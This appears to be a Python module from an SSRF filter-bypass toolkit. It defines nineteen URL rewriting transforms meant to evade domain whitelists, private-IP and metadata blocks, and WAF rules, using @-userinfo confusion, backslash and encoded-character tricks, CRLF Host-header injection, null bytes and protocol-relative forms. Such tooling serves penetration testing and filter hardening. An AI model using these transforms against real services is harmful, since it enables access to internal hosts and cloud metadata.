"""Category B: URL parsing differential transforms."""

from __future__ import annotations

from ..url_utils import mixed_case, parse_url, format_host
from .base import Transform


class AtUserinfo(Transform):
    id = "at_userinfo"
    name = "@ 用户信息混淆"
    category = "url_parse"
    description = "把当前主机与端口整体作为 userinfo 放到 example.com 之前，生成 host 指向 example.com 的 URL。"
    applicable_when = ["domain_whitelist", "private_ip_blocked", "metadata_blocked", "regex_waf"]
    risk_note = (
        "这是解析差异探针：多数现代解析器按最后一个 @ 取主机，实际会访问 example.com；"
        "用于观察过滤器与请求库是否采用同一解析规则，并不保证仍指向原内网主机。"
    )
    blocked_by = ["dot_filtered", "at_filtered"]
    example = "http://127.0.0.1@example.com/"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.authority or "@" in parsed.authority:
            return target
        return parsed.render(authority=f"{parsed.authority}@example.com")


class AtReverseConfusion(Transform):
    id = "at_reverse_confusion"
    name = "反向 @ 混淆"
    category = "url_parse"
    description = "把 example.com 作为 userinfo 放在现有主机之前，使 @ 之后的原主机仍是实际连接目标。"
    applicable_when = [
        "domain_whitelist",
        "private_ip_blocked",
        "metadata_blocked",
        "localhost_blocked",
        "dns_rebind_blocked",
    ]
    risk_note = (
        "只有把最后一个 @ 之后部分视为主机的解析器才会连接原主机；"
        "若过滤器只截取 @ 之前的内容，可能把它误判为 example.com。"
    )
    blocked_by = ["dot_filtered", "at_filtered"]
    example = "http://example.com@127.0.0.1/"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.authority:
            return target
        return parsed.render(authority=f"example.com@{parsed.authority}")


class MultiAt(Transform):
    id = "multi_at"
    name = "多 @ 解析差异"
    category = "url_parse"
    description = "在 authority 前加入 a@b@，制造多个 @ 以观察解析器选择哪一段作为 userinfo。"
    applicable_when = ["domain_whitelist", "private_ip_blocked"]
    risk_note = "不同解析器对多个 @ 的分割策略可能不同；通常仍以最后一个 @ 为界。"
    blocked_by = ["dot_filtered", "at_filtered"]
    example = "http://a@b@127.0.0.1/"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.authority:
            return target
        return parsed.render(authority=f"a@b@{parsed.authority}")


class FragmentTruncate(Transform):
    id = "fragment_truncate"
    name = "# 片段截断"
    category = "url_parse"
    description = "在 URL 末尾追加 #@example.com；片段通常不会发送到服务端，可观察过滤器是否错误解析片段。"
    applicable_when = ["at_filtered", "question_filtered", "hash_filtered", "regex_waf"]
    risk_note = "片段不会到达服务端，因此它只影响客户端/过滤器解析；服务端看到的路径与查询保持不变。"
    blocked_by = ["hash_filtered"]
    example = "http://127.0.0.1/#@example.com"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.host:
            return target
        without_fragment = parsed.rest.split("#", 1)[0]
        return parsed.render(rest=f"{without_fragment}#@example.com")


class QueryConfusion(Transform):
    id = "query_confusion"
    name = "? 查询混淆"
    category = "url_parse"
    description = "在路径末尾追加查询串 ?@example.com，替换原有查询，用于测试过滤器是否把查询内容当作 authority。"
    applicable_when = ["at_filtered", "hash_filtered", "regex_waf"]
    risk_note = "查询串会发送到服务端但通常不参与主机选择；适合观察解析器差异，而非改变实际目标主机。"
    blocked_by = ["question_filtered"]
    example = "http://127.0.0.1/?@example.com"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.host:
            return target
        path = parsed.path or "/"
        return parsed.render(rest=f"{path}?@example.com")


class SemicolonPathParam(Transform):
    id = "semicolon_path_param"
    name = "分号路径参数"
    category = "url_parse"
    description = "在路径前插入分号，例如 /admin 变为 ;/admin，观察路径参数或归一化差异。"
    applicable_when = ["at_filtered", "question_filtered"]
    risk_note = "部分 Java/旧式路由容器把分号后的内容视为路径参数；现代框架通常只当作普通路径字符。"
    example = "http://127.0.0.1;/admin"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.host:
            return target
        rest = parsed.rest
        if rest.startswith("/"):
            return parsed.render(rest=f";{rest}")
        if not rest:
            return parsed.render(rest=";/")
        return parsed.render(rest=f";/{rest}")


class BackslashConfusion(Transform):
    id = "backslash_confusion"
    name = "反斜杠混淆"
    category = "url_parse"
    description = "在 authority 后插入 \\@example.com，利用部分解析器把反斜杠当作斜杠的差异。"
    applicable_when = ["domain_whitelist"]
    risk_note = "WHATWG URL 解析器通常把 \\ 当 /，传统 RFC 解析器可能当作普通字符；行为差异很大。"
    blocked_by = ["backslash_filtered"]
    example = "http://127.0.0.1\\@example.com/"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.authority or not parsed.host:
            return target
        return parsed.render(authority=f"{parsed.authority}\\@example.com", rest=parsed.rest or "/")


class DoubleBackslash(Transform):
    id = "double_backslash"
    name = "双反斜杠混淆"
    category = "url_parse"
    description = "在 authority 后插入 \\\\example.com，测试解析器对双反斜杠的归一化差异。"
    applicable_when = ["domain_whitelist"]
    risk_note = "不同解析器可能把 \\\\ 归一化为 //，也可能保留为路径的一部分；仅用于解析差异探测。"
    blocked_by = ["backslash_filtered"]
    example = "http://127.0.0.1\\\\example.com/"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.authority or not parsed.host:
            return target
        return parsed.render(authority=f"{parsed.authority}\\\\example.com", rest=parsed.rest or "/")


class ProtocolRelative(Transform):
    id = "protocol_relative"
    name = "协议相对 URL"
    category = "url_parse"
    description = "去掉协议，仅保留 //host/path，让当前页面或请求上下文决定 http/https。"
    applicable_when = ["scheme_whitelist_http", "colon_filtered", "slash_filtered", "length_limit"]
    risk_note = "只有能解析协议相对 URL 的调用方才会补全协议；如果黑名单在拼接协议之前检查主机，可能被绕过。"
    example = "//127.0.0.1/"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.host:
            # Also make query-fragment strategies useful: ?next=http://host/x
            # becomes ?next=//host/x when the part after '=' is absolute.
            equals = target.find("=")
            if equals != -1:
                prefix = target[: equals + 1]
                value = target[equals + 1 :]
                embedded = parse_url(value)
                if embedded.has_authority and embedded.host and (embedded.scheme or embedded.prefix == "//"):
                    return f"{prefix}//{embedded.authority}{embedded.rest}"
            return target
        return f"//{parsed.authority}{parsed.rest}"


class NoScheme(Transform):
    id = "no_scheme"
    name = "无协议主机"
    category = "url_parse"
    description = "去掉 scheme:// 与协议相对前缀，只保留主机、端口与路径。"
    applicable_when = ["scheme_whitelist_http", "colon_filtered", "length_limit"]
    risk_note = "调用方必须自动补全协议才可用；部分 HTTP 客户端会拒绝没有 scheme 的 URL。"
    example = "127.0.0.1/"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.host:
            return target
        if parsed.scheme or parsed.prefix == "//":
            return f"{parsed.authority}{parsed.rest}"
        return target


class MixedCaseScheme(Transform):
    id = "mixed_case_scheme"
    name = "协议大小写混合"
    category = "url_parse"
    description = "将协议按交替大小写重写，例如 http 变为 HtTp。"
    applicable_when = ["scheme_whitelist_http", "case_sensitive", "regex_waf"]
    risk_note = "RFC 3986 规定协议大小写不敏感；若过滤器做大小写敏感匹配，可能漏掉该形式。"
    example = "HtTp://127.0.0.1/"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.scheme or not parsed.has_authority:
            return target
        new_prefix = mixed_case(parsed.scheme) + parsed.prefix[len(parsed.scheme) :]
        return parsed.render(prefix=new_prefix)


class ExtraSlash(Transform):
    id = "extra_slash"
    name = "协议多余斜杠"
    category = "url_parse"
    description = "在协议后的 // 中再插入一个 /，生成类似 http:///host/ 的形式。"
    applicable_when = ["scheme_whitelist_http"]
    risk_note = "只有会折叠多余斜杠的解析器才能访问原主机；多数现代客户端会把它当成无效或不同路径。"
    example = "http:///127.0.0.1/"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.host:
            return target
        if parsed.scheme and parsed.prefix.endswith("://"):
            return parsed.render(prefix=f"{parsed.scheme}:///")
        if parsed.prefix == "//":
            return parsed.render(prefix="///")
        return target


class LeadingCtrlChar(Transform):
    id = "leading_ctrl_char"
    name = "路径控制字符 %09"
    category = "url_parse"
    description = "在路径的第一个 / 后插入 %09（制表符），例如 /admin 变为 /%09admin。"
    applicable_when = ["regex_waf", "keyword_filter"]
    risk_note = "部分解码器会在路径归一化时删除或忽略控制字符，从而产生路径匹配差异。"
    example = "http://127.0.0.1/%09"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.host:
            return target
        path = parsed.path
        if path.startswith("/"):
            new_path = "/%09" + path[1:]
        elif path:
            new_path = "/%09" + path
        else:
            new_path = "/%09"
        return parsed.render(rest=new_path + parsed.tail)


class CRLFInjection(Transform):
    id = "crlf_injection"
    name = "CRLF 头部注入探针"
    category = "url_parse"
    description = "在路径末尾追加编码后的 CRLF 与 Host 头文本，用于测试请求头注入或日志注入场景。"
    applicable_when = ["regex_waf"]
    risk_note = "仅生成字符串，不发送请求。需要目标、代理或日志组件对 %0d%0a 进行二次解码才可能形成头部注入；example.com 是占位主机。"
    example = "http://127.0.0.1/%0d%0aHost:example.com"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.host:
            return target
        path = parsed.path or "/"
        if not path.startswith("/"):
            path = "/" + path
        return parsed.render(rest=f"{path}%0d%0aHost:example.com{parsed.tail}")


class TabCharacter(Transform):
    id = "tab_character"
    name = "制表符截断"
    category = "url_parse"
    description = "在 authority 与路径之间插入编码制表符 %09，例如 http://127.0.0.1%09/。"
    applicable_when = ["regex_waf", "keyword_filter"]
    risk_note = "某些解析器会去掉 URL 中的控制字符，使主机与路径边界发生变化；现代解析器通常拒绝。"
    example = "http://127.0.0.1%09/"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.host:
            return target
        rest = parsed.rest if parsed.rest.startswith("/") else f"/{parsed.rest}"
        return parsed.render(authority=f"{parsed.authority}%09", rest=rest)


class NullByte(Transform):
    id = "null_byte"
    name = "空字节后缀"
    category = "url_parse"
    description = "在 authority 后拼接 %00.example.com，测试旧解析器在空字节处的截断差异。"
    applicable_when = ["domain_whitelist"]
    risk_note = "现代语言与解析器通常直接拒绝 %00；仅旧式 C 字符串接口可能存在截断行为。"
    blocked_by = ["dot_filtered"]
    example = "http://127.0.0.1%00.example.com/"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.authority or not parsed.host:
            return target
        return parsed.render(authority=f"{parsed.authority}%00.example.com", rest=parsed.rest or "/")


class OmitPort(Transform):
    id = "omit_port"
    name = "省略端口"
    category = "url_parse"
    description = "删除显式端口，仅保留主机与路径，依赖协议默认端口。"
    applicable_when = ["colon_filtered", "length_limit"]
    risk_note = "仅当原端口就是协议默认端口（http 80 / https 443）时才保持同一目标；否则目标会改变。"
    example = "http://127.0.0.1/admin"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.port:
            return target
        userinfo = f"{parsed.userinfo}@" if parsed.userinfo else ""
        authority = f"{userinfo}{format_host(parsed.host)}"
        return parsed.render(authority=authority)


class AtEncoded(Transform):
    id = "at_encoded"
    name = "@ 编码绕过"
    category = "url_parse"
    description = "在 authority 前加入 example.com%40，生成不含字面 @ 的 userinfo 变体。"
    applicable_when = ["at_filtered"]
    risk_note = "要求调用方先做百分号解码，再按 @ 分离 userinfo；否则它只是主机名的一部分。"
    blocked_by = ["dot_filtered"]
    example = "http://example.com%40127.0.0.1/"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.authority or not parsed.host:
            return target
        return parsed.render(authority=f"example.com%40{parsed.authority}")


class BackslashEncoded(Transform):
    id = "backslash_encoded"
    name = "反斜杠编码绕过"
    category = "url_parse"
    description = "用 %5c 代替字面反斜杠，在 authority 后拼接 %5c@example.com。"
    applicable_when = ["backslash_filtered"]
    risk_note = "需要解析器在分离 authority 前把 %5c 解码为反斜杠；不会发送请求。"
    blocked_by = ["dot_filtered", "at_filtered"]
    example = "http://127.0.0.1%5c@example.com/"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority or not parsed.authority or not parsed.host:
            return target
        return parsed.render(authority=f"{parsed.authority}%5c@example.com", rest=parsed.rest or "/")


TRANSFORMS = [
    AtUserinfo,
    AtReverseConfusion,
    MultiAt,
    FragmentTruncate,
    QueryConfusion,
    SemicolonPathParam,
    BackslashConfusion,
    DoubleBackslash,
    ProtocolRelative,
    NoScheme,
    MixedCaseScheme,
    ExtraSlash,
    LeadingCtrlChar,
    CRLFInjection,
    TabCharacter,
    NullByte,
    OmitPort,
    AtEncoded,
    BackslashEncoded,
]
